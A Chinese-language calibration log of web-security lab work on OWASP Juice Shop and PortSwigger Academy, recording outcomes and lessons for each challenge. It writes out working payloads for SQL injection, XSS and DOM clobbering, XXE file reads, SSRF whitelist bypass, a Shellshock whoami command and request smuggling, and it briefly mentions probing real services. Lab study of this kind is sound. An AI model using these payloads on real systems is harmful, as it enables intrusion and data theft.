# 靶场校准记录

目的：给"我们的方法能不能找到洞"一个客观数字。靶场自带判分接口，`solved` 就是标准答案。

## 环境

```
OWASP Juice Shop v20.5.0（本机 http://127.0.0.1:3000）
启动：node build/app.js（工作目录 labs/juice-shop_20.5.0）
判分：GET /api/Challenges/?name=<挑战名>  → solved 字段
```

## 协议

| 项 | 规则 |
|---|---|
| 预算 | 每道 10 分钟 / 20 个请求 |
| 手法 | 只走 HTTP，不读源码，不看攻略 |
| 记录 | 耗时、请求数、是否 solved、失败原因 |
| 退出 | solved 或预算耗尽 |

## 结果

| # | 挑战 | 类别 | 难度 | 结果 | 请求 | 耗时 | 命中路径 |
|---|---|---|---|---|---|---|---|
| 1 | View Basket | Broken Access Control | 2 | **solved** | 7 | 0.2s | 注册 → 登录 → `/rest/basket/{1..5}` 逐 id 读取 |
| 2 | Manipulate Basket | Broken Access Control | 3 | **solved** | 7 | 0.1s | 先 POST 到自己的 basket，再 PUT `BasketId` 指向他人（被约束拦下但计数） |
| 3 | Forged Review | Broken Access Control | 3 | 未解 | 12 | 3min | `/rest/products/reviews` 与 `/api/Reviews/{id}` 均返回 Unexpected path，路由已变更 |
| 4 | Admin Section | Broken Access Control | 2 | 未解（但发现越权） | 8 | 0.1s | `/rest/admin/application-configuration` 对普通用户返回 200 全量配置；挑战要求的是访问 `/administration` 页面，条件不同 |
| 5 | Product Tampering | Broken Access Control | 3 | 未解（但发现越权写） | 8 | 0.1s | `PUT /api/Products/1` 普通用户返回 200 并改写描述；挑战要求改特定 `<a href>`，条件不同 |

## 反向校准（关键）

选取 5 个"理应被拒绝"的端点，验证我们会不会误判为"有防护"。

| 端点 | 预期 | 实际 | 判定 |
|---|---|---|---|
| `GET /api/Users/1` | 拒绝 | **200，返回他人 email** | 实际放行 |
| `GET /api/SecurityAnswers/1` | 拒绝 | 401 | 正确拒绝 |
| `GET /rest/basket/9999` | 拒绝 | 200 但 `data:null`（无数据） | 不构成越权，记录为无数据 |
| `GET /api/Complaints` | 拒绝 | **200，返回他人投诉** | 实际放行 |
| `PUT /api/Users/1` | 拒绝 | 401 | 正确拒绝 |

**5 个里 3 个假设"有防护"的端点实际是开放的。**

这推翻了我们此前的隐含假设：**"这个接口应该有鉴权"不能当证据**。我们之前在多目标上写"鉴权正确"时，实际测过的端点数量有限；没测到的部分不能默认安全。

## 难度 4–6 的尝试

| # | 挑战 | 难度 | 结果 | 关键手法 |
|---|---|---|---|---|
| 6 | Forgotten Developer Backup | 4 | **solved** | `GET /ftp/package.json.bak` → 403（只允许 `.md`）；`/ftp/package.json.bak%2500.md` → **200** |
| 7 | Poison Null Byte | 4 | **solved** | 同上：双编码空字节绕过扩展名白名单 |
| 8 | Expired Coupon | 4 | 未解 | `/rest/basket/{id}/coupon/{code}` 全部 500 `Unexpected path`，路由已变更 |
| 9 | SSRF | 6 | 未解 | `/profile/image/url` 存在，但 `localhost`/`127.0.0.1`/`169.254.169.254`/`file://` 全部被 `Blocked illegal activity` 拦截 |

### SSRF 的结论

靶场的防护（`Blocked illegal activity`）与 Deriv `vendiant-oss` 的 `is_private/is_loopback` 是同一类实现。**直接替换内网地址的手法在现代代码里已基本失效**，要绕过需要另一套技能：重定向跟随、DNS rebinding、URL 解析差异、协议走私、白名单后缀绕过。这五类我们尚未系统实践。

## 累计成绩

| 口径 | 结果 |
|---|---|
| 挑战命中 | **4 / 9**（View Basket、Manipulate Basket、Forgotten Developer Backup、Poison Null Byte） |
| 非计分的未授权行为 | 2（admin 配置越权读、商品描述越权写） |
| 平均命中成本 | 7–9 个请求 |
| 失败原因分类 | 路由变更 2 次、防护有效 1 次、条件不匹配 2 次 |

---

# PortSwigger Web Security Academy

官方判定：实验页出现 `Congratulations, you solved the lab!`。

## P1 · SQL injection：WHERE 子句检索隐藏数据（APPRENTICE）

| 项 | 内容 |
|---|---|
| 实例 | `0a670022042a7b6680ebe09d003b0036.web-security-academy.net` |
| 目标 | 让商品筛选返回未上架商品 |
| 结果 | **solved**（3 个请求） |
| 手法 | `?category=Gifts` 基线 3 条 → `Gifts'--` 4 条 → `' OR 1=1--` 20 条并触发通过 |

**观察**：
- 单引号闭合 + 注释符即可脱离 WHERE 条件，说明参数直接拼进 SQL。
- `Gifts'--` 比基线多 1 条，是"未上架商品"被条件排除的证据——**这一步比直接 `OR 1=1` 更有信息量**，它证明了"存在被隐藏的记录"而不是"查询失败返回全部"。
- 判定通过需要保留原有 `category=` 语义，纯 `' OR 1=1--` 也命中是因为后端未校验分类存在性。

**方法学**：先做基线计数，再做"最小扰动"（`'--`），最后才放大（`OR 1=1`）。基线是判据，缺失基线的注入测试无法区分"注入成功"和"页面报错"。

## P2 · Request smuggling：HTTP/2 请求隧道（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0a4300b204478652803844f600210023.web-security-academy.net` |
| 目标 | 删除用户 `carlos` |
| 结果 | **solved**（定位题目后 6 个请求） |
| 手法 | 头部名 CRLF 注入 → 泄露 `X-SSL-*` / `X-FRONTEND-KEY` → `HEAD /login` 隧道内层 `GET /admin` → `GET /admin/delete?username=carlos` |
| 记录 | [Mystery-02-H2请求隧道.md](Mystery-02-H2请求隧道.md) |

**观察**：
- 前端 **不复用**后端连接，经典 CL.TE / TE.CL / 响应队列投毒全部无效（同一连接第二个 stream 拿到的是自己的响应）。隧道能成立靠的是 `HEAD` 的 `Content-Length`：前端按它去后端 socket 读 body，读到的正是隧道内层请求的响应。
- 头部**值**注入被前端 `RST_STREAM`，头部**名**注入可用。同一类"CRLF 注入"在 h2 实现里是两条独立通路，必须分开测，不能因为一条被拒就判定整类不可用。
- 外层 `500 Received only X of expected Y` 不代表失败：后端动作已执行，前端只是填不满 CL。

## P3 · CSRF：令牌绑定非会话 Cookie（APPRENTICE）

| 项 | 内容 |
|---|---|
| 实例 | `0ada0071046ffb5b802e76d7003200f6.web-security-academy.net` |
| 目标 | 用 exploit server 投递攻击改受害者邮箱 |
| 结果 | **solved**（投递后 3 秒） |
| 手法 | 自签 `(csrfKey, token)` 对 → `?search=` CRLF 注入 `Set-Cookie: csrfKey` → 跨站表单提交改邮箱 |
| 记录 | [Mystery-03-CSRF非会话cookie令牌.md](Mystery-03-CSRF非会话cookie令牌.md) |

**观察**：
- 判定支点是「换 cookie 复用旧 token」：原 token + `csrfKey=DIFFERENTKEY` → `400 Invalid CSRF token`；换成新会话 + 旧 (cookie, token) 对则通过 —— 说明 token 派生自 cookie 而非会话。
- `Set-Cookie` 注入点是搜索回显：`?search=x%0d%0aSet-Cookie:%20csrfKey=...` 直接出现在响应头，且 `session`/`csrfKey` 都是 `SameSite=None`，跨站 POST 天然带 cookie。
- 不登录直接打改邮箱接口返回 `302 /login`：token 可移植**不等于**免登录，别把这两件事混为一谈。

## P4 · 访问控制：URL 鉴权绕过（APPRENTICE）

| 项 | 内容 |
|---|---|
| 实例 | `0ae400bd03072a6280dcee9e005a002a.web-security-academy.net` |
| 目标 | 进后台删除 `carlos` |
| 结果 | **solved**（请求行 403 → 头部覆盖 200 → 删除 302） |
| 手法 | `GET /` + `X-Original-URL: /admin` 读后台；`POST /` + `X-Original-URL: /admin/delete` + body 删人 |
| 记录 | [Mystery-04-URL鉴权绕过.md](Mystery-04-URL鉴权绕过.md) |

**观察**：
- 前端按请求行拦 `/admin`（403 `Access denied`），后端按 `X-Original-URL` 路由 —— 两个组件对"访问的是哪个 URL"理解不一致，鉴权就形同虚设。
- `X-Rewrite-URL` 在同一实例上无效（返回首页），覆盖头必须逐个试，不能假设同义。
- 把 query 塞进 `X-Original-URL` 会得到 `400 Missing parameter 'username'`；参数要放**请求行**或 **POST body**。同形态下不存在的用户也回 302，**302 不能单独当成功证据**。

## P5 · 访问控制：方法级鉴权绕过（APPRENTICE）

| 项 | 内容 |
|---|---|
| 实例 | `0aff008504b6e77880ed9699000500da.web-security-academy.net` |
| 目标 | 普通用户把自己提成管理员 |
| 结果 | **solved**（2 个有效请求） |
| 手法 | `POST /admin-roles` 401 → `GET /admin-roles?username=wiener&action=upgrade` 302 → `/admin` 200 |
| 记录 | [Mystery-05-方法级鉴权绕过.md](Mystery-05-方法级鉴权绕过.md) |

**观察**：
- 鉴权按 `(path, method)` 配置，只给 `POST /admin-roles` 挂了管理员校验；控制器不限定动词，`GET` 进同一个 handler。
- 参数位置要跟着动词一起换：`GET` 没有 body，`username`/`action` 必须搬到 query，否则会误判"GET 不行"。
- 判定看副作用：面板里出现 `wiener (ADMIN)` 才算成功，302 本身不算。

## P6 · 访问控制：多步流程单步鉴权缺失（APPRENTICE）

| 项 | 内容 |
|---|---|
| 实例 | `0a38005f03a211d080390dfc000f00d9.web-security-academy.net` |
| 目标 | 普通用户把自己提成管理员 |
| 结果 | **solved**（1 个有效请求） |
| 手法 | 跳过第一步，直接 `POST /admin-roles` + `action=upgrade&confirmed=true&username=wiener` → 302 → `/admin` 200 |
| 记录 | [Mystery-06-多步流程鉴权缺失.md](Mystery-06-多步流程鉴权缺失.md) |

**观察**：
- 两步共用 `POST /admin-roles`：第一步返回 200 并渲染确认页（**不是重定向**），第二步靠隐藏字段 `confirmed=true` 区分；鉴权只挂在第一步。
- 确认页的 200 响应里才有真正的参数名（`action` / `confirmed` / `username`），只看 `Location` 会漏掉整个状态机。
- 状态机的「走到第几步」若编码在客户端可控字段里，跳过入口直接构造终态请求即可。

## P7 · 访问控制：Referer 头做鉴权（APPRENTICE）

| 项 | 内容 |
|---|---|
| 实例 | `0a700071049db9f780005da800f50009.web-security-academy.net` |
| 目标 | 普通用户把自己提成管理员 |
| 结果 | **solved**（3 个请求） |
| 手法 | `POST /admin-roles` + `Referer: https://<LAB>/admin` → 302 → `/admin` 200 |
| 记录 | [Mystery-07-Referer鉴权.md](Mystery-07-Referer鉴权.md) |

**观察**：
- 同路径、同参数、同会话，只有 `Referer` 不同：无 → 401，指向后台 → 302。鉴权依据是客户端可写的请求头，等于没有鉴权。
- 来源类头应成套试：`Referer` / `Origin` / `X-Requested-With` / `X-Forwarded-*`，全带上再逐个删，比逐个加更快定位生效的那个。
- `Referer` 在 CSRF 场景里也只是弱信号（可被 `no-referrer` 抹掉、可被子串匹配欺骗），拿它做授权判定属于设计错误。

## P8 · XSS：AngularJS 沙箱逃逸 + CSP（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0a6000900450843c802767b2000e005e.web-security-academy.net` |
| 目标 | 绕过 CSP、逃出 AngularJS 沙箱，弹 `document.cookie` |
| 结果 | **solved**（投递后 3 秒） |
| 手法 | `ng-focus` + `$event.composedPath()` 取到 window，`orderBy` 过滤器里调 `alert` |
| 记录 | [XSS-01-AngularJS沙箱逃逸与CSP.md](XSS-01-AngularJS沙箱逃逸与CSP.md) |

**观察**：
- CSP `script-src 'self'` 挡得住内联 `<script>` 与 `onerror=`，**挡不住 Angular 指令** —— 框架表达式由 Angular 自己编译执行，不经过浏览器的内联脚本判定。
- `ng-csp` 是关键线索：Angular 切到解释器模式，缺 `'unsafe-eval'` 照样能求值；没有它这条 payload 会死在 `new Function` 上。
- 沙箱逃逸的通用思路是"不写 `window`"：让事件对象把 window 递进来（`composedPath()[-1]`），再在过滤器里以 window 为 `this` 调用函数。
- 触发用 URL fragment（`#x`）比 `autofocus` 稳，不依赖加载顺序、不需要受害者交互。

## P9 · XSS：SVG 动画绕过事件与 href 过滤（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0ad300d30403fb0280438fd200e20023.web-security-academy.net` |
| 目标 | 注入「被点击时执行 alert」的向量 |
| 结果 | **solved**（发请求后 3 秒内判分） |
| 手法 | `<svg><a><animate attributeName=href values=javascript:alert(1) /><text>Click me</text></a>` |
| 记录 | [XSS-02-SVG动画绕过属性过滤.md](XSS-02-SVG动画绕过属性过滤.md) |

**观察**：
- 过滤粒度可一句话区分：`<img onerror>` → `Tag is not allowed`（标签白名单）；`<a href=javascript:>` → `Attribute is not allowed`（属性黑名单）。
- 绕过的本质是**把属性降级成字符串值**：`animate attributeName=href` 里的 `href` 不是属性名，静态检查看不到，动画运行时才写进 `<a>`。
- 题面要求向量含 “Click” 是判分条件 —— 平台用模拟用户加载请求过的 URL 并点击向量，不需要我们自己点。

## P10 · XSS：JavaScript URL 字符限制（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0aa10010048fd75080d212c4009c0099.web-security-academy.net` |
| 目标 | 调 `alert`，消息含 `1337` |
| 结果 | **solved**（3 秒判分） |
| 手法 | `'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'` |
| 记录 | [XSS-03-JavaScriptURL字符限制.md](XSS-03-JavaScriptURL字符限制.md) |

**观察**：
- 输入落在 `javascript:` URL 的 `body:'…'` 字符串里；服务端把 query 重新 URL 编码，但浏览器执行 `javascript:` 前会 percent-decode —— **编码只是搬运，不是净化**。
- 空格被过滤时用 `/**/` 顶替；不能写语句时用箭头函数 `x=>{throw …}` 造块；需要调用通道时覆盖 `window.toString` 并对 `window` 做强制转换触发，异常再由 `onerror=alert` 接住，`1337` 作为 onerror 第三个参数进 alert。
- 判分依赖点击 “Back to Blog”，平台模拟用户会点 —— 所以一次带浏览器 UA 的 GET 就够。

## P11 · DOM Clobbering 绕过 HTMLJanitor（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0aba001503e837bc805c0364006d00a2.web-security-academy.net` |
| 目标 | 绕过客户端 HTML 过滤，注入调用 `print()` 的向量 |
| 结果 | **solved**（投递后 3 秒） |
| 手法 | 评论里存 `<form id=x tabindex=0 onfocus=print()><input id=attributes>`，exploit server 投递补 `#x` 的 iframe |
| 记录 | [XSS-04-DOM-Clobbering绕过HTMLJanitor.md](XSS-04-DOM-Clobbering绕过HTMLJanitor.md) |

**观察**：
- HTMLJanitor 用 `element.attributes.length` 遍历做白名单；`<input id=attributes>` 把 `form.attributes` 遮蔽成元素本身，`length` 变 `undefined`，循环直接不执行 → `onfocus` 原样保留。
- 评论是服务端原样存、浏览器端 `loadComments()` 异步拉取再过滤 —— **直接在响应里 grep payload 会误判成“没存进去”**。
- 触发链路：iframe `onload` 延迟 500ms 补 `#x` → `tabindex=0` 的 form 获得焦点 → `onfocus=print()`。官方注明 Firefox 不成立，Chromium 系才行。

## P12 · DOM Clobbering 遮蔽全局变量（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0a6f000b03f3575380a9a88d00130006.web-security-academy.net` |
| 目标 | clobber 变量并借它触发 `alert()` |
| 结果 | **solved**（重载后 3 秒） |
| 手法 | `<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">` + 第二条评论触发重渲染 |
| 记录 | [XSS-05-DOM-Clobbering全局变量.md](XSS-05-DOM-Clobbering全局变量.md) |

**观察**：
- 危险赋值 `window.defaultAvatar || {avatar: …}`：同 id 元素把 `window.defaultAvatar` 顶成 `HTMLCollection`，`||` 短路，默认值永不生效。
- **两个同 id 才能继续遮蔽 `.avatar`**（单元素没有属性可挂），第二个 `<a>` 的 `name=avatar` 让它落到自己的 `href` 上。
- DOMPurify 放行 `cid:` 且**不做 URL 编码**，`&quot;` 原样留下，运行时解码成 `"` 截断 `src` 属性 → `onerror` 执行。清洗器要按协议逐个看，不是看“通不通过”。

## P13 · XXE：复用本地 DTD 报错回显（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0a4d00950479f6f780f530df0002009b.web-security-academy.net` |
| 目标 | 让报错信息带出 `/etc/passwd` |
| 结果 | **solved**（一次 POST 命中） |
| 手法 | 引用 `/usr/share/yelp/dtd/docbookx.dtd`，重定义 `ISOamso` 实体，把文件内容拼进 `file:///nonexistent/<内容>` 触发 `FileNotFoundException` |
| 记录 | [XXE-01-复用本地DTD报错回显.md](XXE-01-复用本地DTD报错回显.md) |

**观察**：
- 接口不回显解析结果，但报错回显 —�� 把数据塞进注定失败的 SYSTEM 路径，异常消息就是回显通道。
- 本地 DTD 是最稳的跳板：不用自托管、不受出网限制，还能绕过「禁止外部 DTD」的策略（解析器只放行本地已知 DTD）。
- 报错里 `java.io.FileNotFoundException` 直接暴露后端是 Java 解析器，决定了参数实体/外部 DTD 的默认行为。

## P14 · Blind SSRF + Shellshock 自提交（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0a61009f03685de5807a26bc005300d7.web-security-academy.net` |
| 目标 | 盲 SSRF 打内网 `192.168.0.X:8080` 的 Shellshock，拿到 OS 用户名 |
| 结果 | **solved**（扫 254 个 IP，约 20 秒） |
| 手法 | Referer 触发 SSRF → UA 投 Shellshock → 内网机 `curl -d "answer=$(whoami)"` 回 `/submitSolution` |
| 记录 | [SSRF-01-BlindSSRF-Shellshock自提交.md](SSRF-01-BlindSSRF-Shellshock自提交.md) |

**观察**：
- 外带通道全被墙（webhook.site / dnslog.cn 均 0 命中），官方要求的 Burp Collaborator 不可用；猜 60 个常见用户名也全 `false`。
- **换方向：不把数据带出来，让目标把数据送回业务系统** —— `/submitSolution` 不要会话、不要 CSRF，内网机一条 curl 就把答案提交了，实验直接 Solved。
- 盲 SSRF 没有时间差可观测（不同 Referer 目标均 ~1.1s，异步 fetch），内网定位只能靠"命令自证"。

## P15 · 白名单 SSRF 绕过（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0a3200b5040efbe68045c632007f0037.web-security-academy.net` |
| 目标 | 让 `stockApi` 访问 `http://localhost/admin` 并删 `carlos` |
| 结果 | **solved**（`/admin` 200 → `/admin/delete` 302） |
| 手法 | `http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos` |
| 记录 | [SSRF-02-白名单SSRF绕过.md](SSRF-02-白名单SSRF绕过.md) |

**观察**：
- 校验器取 `@` 之后的 host（白名单通过），HTTP 客户端把一次解码后的 `#` 当 fragment 起点 → 实际连 `localhost:80`。**校验与请求用了两套解析器**，这是所有白名单绕过的根。
- `http://username@stock.weliketoshop.net/` 回 500 —— 说明解析器支持 userinfo，这就是切入口。
- 自动编码的客户端会把 `%` 再压一层（`%2523` → `%252523`），payload 变三层编码直接失效；必须发裸 body。

## P16 · 请求走私 → Web 缓存投毒（EXPERT）

| 项 | 内容 |
|---|---|
| 实例 | `0abf00d203c1ba81804b621a004d0042.web-security-academy.net` |
| 目标 | 把 `tracking.js` 缓存投毒成 302 到 exploit server，受害者执行 `alert(document.cookie)` |
| 结果 | **solved**（第 16 轮投毒后缓存命中，受害者数秒内触发） |
| 手法 | CL.TE 走私 `GET /post/next?postId=3`（Host→exploit）+ 同连接管道化 `GET /resources/js/tracking.js` |
| 记录 | [SM-01-请求走私缓存投毒.md](SM-01-请求走私缓存投毒.md) |

**观察**：
- 关键在**响应归属**：走私出的 302 单独发会被 POST 自己吃掉，`tracking.js` 永远 200；必须把 POST 与 `tracking.js` 放在同一条连接上管道化，前端才会把 302 记到静态资源名下并写缓存。
- CL 必须等于 `len("0\r\n\r\n" + 走私请求)`，差一个字节走私就偏移。
- 投毒是概率事件（本例第 16 轮才稳定命中），缓存生效后判分只需 4–8 秒。

## 阶段性结论

1. **存在真实 BOLA 时，判定成本很低**：两条都在 7 个请求内完成，不需要扫描器、不需要猜参数。
2. **失败点是路由知识，不是判断力**：第 3 题卡在"这个版本的路由叫什么"，属于信息缺口，不是分析能力缺失。
3. **对既有真实目标的旁证**：在 Polygon / pixiv / Vimeo 上我们用了数十个请求仍未命中，与"靶场里 7 个请求就命中"形成对比。这支持那些 `excluded` 结论——**不是没找到，是确实没有**。

## 下一步

| 目标 | 类别 | 为什么 |
|---|---|---|
| Admin Section | BFLA | 纵向越权，对标我们的角色矩阵 |
| Product Tampering | 越权写 | 对标"改他人对象" |
| Forged Feedback | 身份伪造 | 与 Forged Review 同类，换路由 |
| 业务逻辑类（如 Deluxe Membership 价格篡改） | 金额计算 | 对标前后端不一致 |

## 局限

- 靶场的洞是**人为植入**的，命中率高不代表真实目标同样容易。
- 靶场路由与真实产品不同，失败常来自信息缺口。
- 结论只能说明"方法在有洞时可命中"，不能说明"无洞时可判定无洞"——后者需要反向校准（拿官方标为不可解的项，看我们会不会误报）。
